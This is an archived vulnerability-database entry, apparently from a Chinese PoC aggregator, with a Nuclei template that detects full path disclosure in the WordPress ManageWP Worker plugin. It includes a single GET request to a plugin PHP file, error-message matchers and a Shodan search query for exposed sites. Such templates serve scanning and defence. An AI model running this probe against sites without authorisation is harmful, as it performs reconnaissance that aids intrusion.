---
title: 'wp-worker-fpd: WordPress ManageWP Worker - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress ManageWP Worker
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-worker-fpd.yaml
biupoc_url: https://poc.biu.life/ti/Phjj1mr1SYVhZ-oW3d2j0PvXNxYeihNmUwOzOUAeAcmuRWDOpz6mLMXJO2UHXEeWsv-X4VfkKD0lHYVBNVZzmq-5lTYLlQzMi5_onjA5qDhFaWo
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-worker-fpd.yaml
- https://s4e.io/tools/wordpress-managewp-worker-full-path-disclosure-scanner
- https://pentest-tools-jwbd3eeob-pentest-tools.vercel.app/vulnerabilities-exploits/wordpress-managewp-worker-full-path-disclosure_28543
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-worker-fpd.yaml
---

# wp-worker-fpd: WordPress ManageWP Worker - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Phjj1mr1SYVhZ-oW3d2j0PvXNxYeihNmUwOzOUAeAcmuRWDOpz6mLMXJO2UHXEeWsv-X4VfkKD0lHYVBNVZzmq-5lTYLlQzMi5_onjA5qDhFaWo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress ManageWP Worker
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress ManageWP Worker plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-worker-fpd

info:
  name: WordPress ManageWP Worker - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress ManageWP Worker plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/worker/
  metadata:
    max-request: 1
    verified: true
    shodan-query: html:"/plugins/worker/"
  tags: debug,wordpress,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/worker/src/MMB/User.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "/plugins/worker/")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:")'
        condition: and
# digest: 4a0a00473045022100dcc13851edb0702d51d840d1ae0f4bfd1f9353b0f10800cf9a98a70279ccb0cb02201800a65cbef9485c65ac13d519534405d4e2cb62159ee0a94f9ba49251db5f2f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-worker-fpd-wordpress-managewp-worker-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-worker-fpd-wordpress-managewp-worker-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-worker-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-worker-fpd.yaml
- https://s4e.io/tools/wordpress-managewp-worker-full-path-disclosure-scanner
- https://pentest-tools-jwbd3eeob-pentest-tools.vercel.app/vulnerabilities-exploits/wordpress-managewp-worker-full-path-disclosure_28543
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-worker-fpd.yaml
